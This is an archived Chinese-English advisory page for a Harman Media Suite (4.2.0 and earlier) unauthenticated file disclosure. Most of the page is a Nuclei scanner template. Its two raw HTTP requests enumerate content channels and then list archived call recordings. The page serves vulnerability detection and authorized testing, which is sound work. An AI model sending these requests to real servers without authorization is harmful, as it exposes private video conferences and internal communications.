---
title: 'harman-media-suite-lfi: Harman Media Suite <= 4.2.0 - Local File Disclosure'
cve: ''
severity: 高危
type: ''
vendor: harman
product: Harman Media Suite
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/harman-media-suite-lfi.yaml
biupoc_url: https://poc.biu.life/ti/mIJLSKD-PvJudjY5iD1A86vyUYnHGMIHoaaY9THlq3tDa6iM8tbW62DWoegltMaqAJ_v1zwRvoF8EB8LuLlY0rbRDenmYztQQYNfw6ITHHkSV57byNuAPpqDUA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/harman-media-suite-lfi.yaml
---

# harman-media-suite-lfi: Harman Media Suite <= 4.2.0 - Local File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mIJLSKD-PvJudjY5iD1A86vyUYnHGMIHoaaY9THlq3tDa6iM8tbW62DWoegltMaqAJ_v1zwRvoF8EB8LuLlY0rbRDenmYztQQYNfw6ITHHkSV57byNuAPpqDUA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Harman Media Suite
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

Harman Media Suite (versions 4.2.0 and below) are vulnerable to possible Local File Disclosure. This allows an unauthenticated user to potentially download attachments and recordings stored within the Media Suite application if anonymous access to the User Portal is enabled.

## PoC

```yaml
id: harman-media-suite-lfi

info:
  name: Harman Media Suite <= 4.2.0 - Local File Disclosure
  author: s4e-io
  severity: high
  description: |
    Harman Media Suite (versions 4.2.0 and below) are vulnerable to possible Local File Disclosure. This allows an unauthenticated user to potentially download attachments and recordings stored within the Media Suite application if anonymous access to the User Portal is enabled.
  impact: |
    Unauthenticated attackers can download attachments and recordings stored within the Harman Media Suite application when anonymous access to the User Portal is enabled, potentially exposing confidential video conferences and internal communications.
  remediation: |
    Update Harman Media Suite to a version newer than 4.2.0 that requires authentication for content channel archives access or disable anonymous access to the User Portal.
  reference:
    - https://github.com/BenTheCyberOne/CVE-2023-39024-5-POC
    - https://sploitus.com/exploit?id=C20FE0B5-806A-5687-850C-75D195576B35
    - https://mediasuite.harman.com/channel-store
  metadata:
    verified: true
    max-request: 2
    vendor: harman
    product: media-suite
    fofa-query: "Harman Media Suite"
  tags: harman,media-suite,lfi,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /userportal/api/rest/contentChannels/?startIndex=0&pageSize=4&sort=TIME&showType=all HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"plcm-content-channel", "privacy", "coverImage")'
          - 'contains(content_type, "application/vnd.plcm.plcm-content-channel-list+json")'
          - 'status_code == 200'
        condition: and
        internal: true

    extractors:
      - type: regex
        name: channelId
        group: 1
        regex:
          - '"channelId":"([^"]+)"'
        internal: true

  - raw:
      - |
        GET /userportal/api/rest/contentChannels/{{channelId}}/archives/?startIndex=0&pageSize=15&sort=time&onlyIncludeApproved=true HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"callId", "displayName", "duration")'
          - 'contains(content_type, "application/vnd.plcm.plcm-csc+json")'
          - 'status_code == 200'
        condition: and
# digest: 490a004630440220012f4627b1921d4e49361f95f0eb834154e3c7d375282ef54e6a943ec98356ff02206a81f3858bddd2da06c996f6095b810459eeac35c203c4cbe4093f7ecec8dc6e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_harman-media-suite-lfi-harman-media-suite-4-2-0-local-file-disclosure.yaml`](../../pocs/2026/2026_harman-media-suite-lfi-harman-media-suite-4-2-0-local-file-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/harman-media-suite-lfi.yaml
